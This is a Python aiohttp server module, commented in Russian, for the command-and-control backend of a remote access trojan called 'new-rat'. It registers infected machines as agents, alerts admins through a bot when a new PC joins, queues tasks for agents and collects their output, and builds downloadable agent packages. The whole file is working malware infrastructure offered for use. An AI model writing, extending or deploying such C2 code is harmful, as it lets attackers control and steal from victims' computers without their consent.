"""aiohttp-приложение C2: регистрация агентов, задачи, результаты, сборки."""
import logging
import secrets
import ssl

from aiohttp import web

from . import builder, config, store

log = logging.getLogger("api")
MAX_BODY = 8 * 1024 * 1024
_bots = []  # пары (bot, chat_id) для уведомлений о новых ПК
ONLINE_AFTER = 15


def register_bot(bot) -> None:
    for chat_id in config.ADMIN_IDS:
        _bots.append((bot, chat_id))


def ssl_ctx() -> ssl.SSLContext | None:
    if not (config.TLS_CERT and config.TLS_KEY):
        return None
    ctx = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
    ctx.load_cert_chain(config.TLS_CERT, config.TLS_KEY)
    return ctx


def client_ip(request: web.Request) -> str:
    fwd = request.headers.get("X-Forwarded-For", "")
    return fwd.split(",")[0].strip() or (request.remote or "")


@web.middleware
async def auth(request: web.Request, handler):
    if request.path == "/healthz":
        return await handler(request)
    given = request.headers.get("X-Secret", "")
    if not config.HOST_SECRET or not secrets.compare_digest(given, config.HOST_SECRET):
        raise web.HTTPUnauthorized(text="bad secret")
    return await handler(request)


async def health(_: web.Request) -> web.Response:
    return web.json_response({"ok": True})


async def register(request: web.Request) -> web.Response:
    data = await request.json()
    res = await store.register(data, client_ip(request))
    if not res["new"]:
        return web.json_response({"id": res["id"]})
    agent = await store.get_agent(res["id"])
    for bot, chat_id in _bots:
        try:
            await bot.notify_new_agent(chat_id, agent)
        except Exception:
            log.exception("notify")
    return web.json_response({"id": res["id"]})


async def task(request: web.Request) -> web.Response:
    agent_id = request.match_info["agent_id"]
    t = await store.next_task(agent_id)
    if t is None:
        await store.touch(agent_id)
    return web.json_response({"task": t})


async def result(request: web.Request) -> web.Response:
    data = await request.json()
    await store.save_result(str(data.get("task_id", "")), data.get("output"), data.get("error") or None)
    return web.json_response({"ok": True})


async def build(request: web.Request) -> web.Response:
    try:
        data = await builder.build_zip(request.query.get("url"))
    except builder.BuildError as exc:
        return web.Response(status=500, text=str(exc))
    return web.Response(
        body=data,
        content_type="application/zip",
        headers={"Content-Disposition": 'attachment; filename="new-rat-agent.zip"'},
    )


async def agents(request: web.Request) -> web.Response:
    limit = min(int(request.query.get("limit", 50)), 200)
    offset = max(int(request.query.get("offset", 0)), 0)
    rows = await store.list_agents(ONLINE_AFTER, limit, offset)
    return web.json_response({"agents": [dict(r) for r in rows], "total": await store.count_agents()})


async def agent_tasks(request: web.Request) -> web.Response:
    rows = await store.history(request.match_info["agent_id"])
    return web.json_response({"tasks": [dict(r) for r in rows]})


def make_app() -> web.Application:
    app = web.Application(middlewares=[auth], client_max_size=MAX_BODY)
    app.router.add_get("/healthz", health)
    app.router.add_post("/api/register", register)
    app.router.add_get("/api/task/{agent_id}", task)
    app.router.add_post("/api/result", result)
    app.router.add_get("/api/build", build)
    app.router.add_get("/api/agents", agents)
    app.router.add_get("/api/agents/{agent_id}/tasks", agent_tasks)
    app.router.add_get("/", lambda _: web.Response(text="new-rat"))
    return app
